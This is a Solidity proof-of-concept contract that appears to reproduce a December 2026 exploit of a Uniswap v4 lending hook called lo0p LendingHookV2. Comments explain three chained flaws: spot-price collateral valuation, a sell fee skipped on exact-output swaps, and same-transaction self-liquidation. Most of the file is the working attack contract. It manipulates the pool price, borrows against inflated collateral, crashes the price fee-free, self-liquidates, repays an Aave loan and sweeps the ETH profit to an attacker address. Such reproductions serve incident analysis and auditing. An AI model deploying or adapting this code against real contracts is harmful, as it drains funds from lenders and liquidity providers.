// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.27;

// Playground reproduction of the 2026-12-15 lo0p (LendingHookV2) incident (Ethereum).
// Same calls as the Foundry suite, cheatcode-free: the attack contract is seeded with
// the ~73 ETH the attacker held across blocks (on-chain it was an Aave v3 credit-delegation
// borrow that settled three blocks earlier; the Playground injects it as the pre-held
// capital, exactly as the offline fork inherits it). The script drives buy() at the fork
// block, then rolls four blocks forward before finish() because borrow() reverts on a
// same-block price move (block.number <= lastSwapBlock). The Aave loan is repaid in full,
// so the ETH swept to the attacker is pure net profit.
//
// Three defects compose:
//   1. borrow() values LOOP collateral at the INSTANT getSlot0 spot and lends 40% of it,
//      guarded only by a one-block lockout that a single block of waiting clears.
//   2. afterSwap() charges the 1% sell fee only on exact-INPUT sells, so an exact-OUTPUT
//      sell pulls ETH out of the pool fee-free and crashes the price.
//   3. liquidate() rate-limits only against lastLiquidationBlock, not swaps, so the crashed
//      position is self-liquidated in the same tx; the hook dumps the collateral into the
//      drained pool and recovers a few ETH against a full-value debt.

address constant PM = 0x000000000004444c5dc75cB358380D2e3dE08A90; // Uniswap v4 PoolManager
address constant LOOP_TOKEN = 0x00000000000050806673B532D7486ac114c1De3F;
address constant HOOK = 0xB0cc755B03aBf0b981Dd57A0FB12b8a54E08facc; // lo0p LendingHookV2
address constant FUNDER = 0x03a71884aF49450F44598cC380E99e27df310f8F; // Aave credit-delegation borrower
address constant AAVE_GATEWAY = 0xd01607c3C5eCABa394D8be377a08590149325722; // WrappedTokenGatewayV3
address constant AAVE_POOL = 0x87870Bca3F3fD6335C3F4ce8392D69350B4fA4E2; // Aave v3 Pool
address constant VDEBT_WETH = 0xeA51d7853EEFb32b6ee06b1C12E6dcCA88Be0fFE; // variableDebtEthWETH
address constant ATTACKER = 0x1111111111111111111111111111111111111111;

int24 constant TICK_SPACING = 60;
uint160 constant MIN_SQRT_PRICE_PLUS_1 = 4_295_128_740;
uint160 constant MAX_USABLE_SQRT_PRICE = 1_461_446_703_485_210_103_287_273_052_203_988_822_378_723_970_341;

struct PoolKey {
    address currency0;
    address currency1;
    uint24 fee;
    int24 tickSpacing;
    address hooks;
}

struct SwapParams {
    bool zeroForOne;
    int256 amountSpecified;
    uint160 sqrtPriceLimitX96;
}

interface IERC20 {
    function balanceOf(
        address
    ) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IUniswapV4PoolManager {
    function unlock(
        bytes calldata data
    ) external returns (bytes memory);
    function swap(
        PoolKey memory key,
        SwapParams memory params,
        bytes calldata hookData
    ) external returns (int256);
    function settle() external payable returns (uint256);
    function sync(
        address currency
    ) external;
    function take(address currency, address to, uint256 amount) external;
}

interface ILendingHook {
    function borrow(
        uint256 collateralLOOP
    ) external returns (uint256 boundBand, uint256 debtETH);
    function liquidate(address user, uint256 boundBand) external;
    function isUnderwater(address user, uint256 boundBand) external view returns (bool);
}

interface IWETHGateway {
    function repayETH(address pool, uint256 amount, address onBehalfOf) external payable;
}

contract Exploit {
    IUniswapV4PoolManager private constant MANAGER = IUniswapV4PoolManager(PM);

    PoolKey private poolKey = PoolKey({
        currency0: address(0), // native ETH
        currency1: LOOP_TOKEN,
        fee: 0,
        tickSpacing: TICK_SPACING,
        hooks: HOOK
    });

    enum Action {
        BUY,
        SELL_EXACT_OUT,
        DUMP
    }

    uint256 private constant BUY_LOOP_OUT = 672_000 ether; // exact-output buy to pump the spot
    uint256 private constant COLLATERAL = 485_000 ether; // posted to borrow()
    uint256 private constant SELL_ETH_OUT = 33 ether; // fee-free exact-output sell

    uint256 public band;

    // Step 1 (fork block): exact-output buy of 672,000 LOOP pumps the spot and sets lastSwapBlock.
    function buy() external {
        MANAGER.unlock(abi.encode(Action.BUY, bytes("")));
    }

    // Steps 3-5 (four blocks later): borrow at the inflated spot, crash the price fee-free,
    // self-liquidate in the same tx.
    function finish() external {
        // borrow() pulls the collateral via transferFrom and lends 40% of its spot value.
        // The spot is the one the buy() pumped; the one-block lockout cleared when the script rolled.
        IERC20(LOOP_TOKEN).approve(HOOK, COLLATERAL);
        (uint256 boundBand, uint256 debt) = ILendingHook(HOOK).borrow(COLLATERAL); // VULN: instant-spot LTV
        band = boundBand;
        debt; // silence unused warning; the lent ETH is now on this contract

        // Exact-output sell: pull 33 ETH out of the pool. afterSwap skips the 1% fee because
        // amountSpecified > 0, so this leg is free. This crashes the LOOP spot price.
        MANAGER.unlock(abi.encode(Action.SELL_EXACT_OUT, bytes("")));

        // Dump the LOOP tail (small exact-input sell; this one pays the 1% fee).
        uint256 tail = IERC20(LOOP_TOKEN).balanceOf(address(this));
        if (tail > 0) {
            MANAGER.unlock(abi.encode(Action.DUMP, abi.encode(tail)));
        }

        // The position is underwater at the crashed spot. liquidate() guards only
        // lastLiquidationBlock, so it runs in the same tx as the crash swaps. The hook dumps the
        // 485,000 LOOP collateral into the drained pool and recovers only a few ETH against the debt.
        require(ILendingHook(HOOK).isUnderwater(address(this), band), "not underwater");
        ILendingHook(HOOK).liquidate(address(this), band); // self-liquidation in the same tx
    }

    // Step 6: repay the Aave loan in full through the real gateway (onBehalfOf the funder), proving
    // the 73 ETH seed was real debt and not free capital.
    function repayAave() external {
        uint256 debt = IERC20(VDEBT_WETH).balanceOf(FUNDER);
        IWETHGateway(AAVE_GATEWAY).repayETH{value: debt + 0.01 ether}(AAVE_POOL, type(uint256).max, FUNDER);
    }

    // Forward the net proceeds to the attacker EOA.
    function sweep() external {
        (bool ok,) = ATTACKER.call{value: address(this).balance}("");
        require(ok, "sweep");
    }

    // Uniswap v4 unlock callback: the attacker acts as its own router.
    function unlockCallback(
        bytes calldata data
    ) external returns (bytes memory) {
        require(msg.sender == PM, "only PM");
        (Action action, bytes memory payload) = abi.decode(data, (Action, bytes));

        if (action == Action.BUY) {
            int256 packed = MANAGER.swap(
                poolKey,
                SwapParams({
                    zeroForOne: true,
                    amountSpecified: int256(BUY_LOOP_OUT),
                    sqrtPriceLimitX96: MIN_SQRT_PRICE_PLUS_1
                }),
                ""
            );
            uint256 ethOwed = uint256(uint128(-int128(packed >> 128))); // amount0 negative = we owe ETH
            MANAGER.sync(address(0));
            MANAGER.settle{value: ethOwed}();
            MANAGER.take(LOOP_TOKEN, address(this), BUY_LOOP_OUT);
            return "";
        }

        if (action == Action.SELL_EXACT_OUT) {
            int256 packed = MANAGER.swap(
                poolKey,
                SwapParams({
                    zeroForOne: false,
                    amountSpecified: int256(SELL_ETH_OUT),
                    sqrtPriceLimitX96: MAX_USABLE_SQRT_PRICE
                }),
                ""
            );
            uint256 loopOwed = uint256(uint128(-int128(packed)));
            MANAGER.sync(LOOP_TOKEN);
            IERC20(LOOP_TOKEN).transfer(PM, loopOwed);
            MANAGER.settle();
            MANAGER.take(address(0), address(this), SELL_ETH_OUT);
            return "";
        }

        // DUMP: exact-input sell of the remaining LOOP.
        uint256 loopIn = abi.decode(payload, (uint256));
        int256 p = MANAGER.swap(
            poolKey,
            SwapParams({
                zeroForOne: false,
                amountSpecified: -int256(loopIn),
                sqrtPriceLimitX96: MAX_USABLE_SQRT_PRICE
            }),
            ""
        );
        uint256 ethOut = uint256(uint128(int128(p >> 128))); // amount0 positive = ETH owed to us
        MANAGER.sync(LOOP_TOKEN);
        IERC20(LOOP_TOKEN).transfer(PM, loopIn);
        MANAGER.settle();
        MANAGER.take(address(0), address(this), ethOut);
        return "";
    }

    receive() external payable {}
}
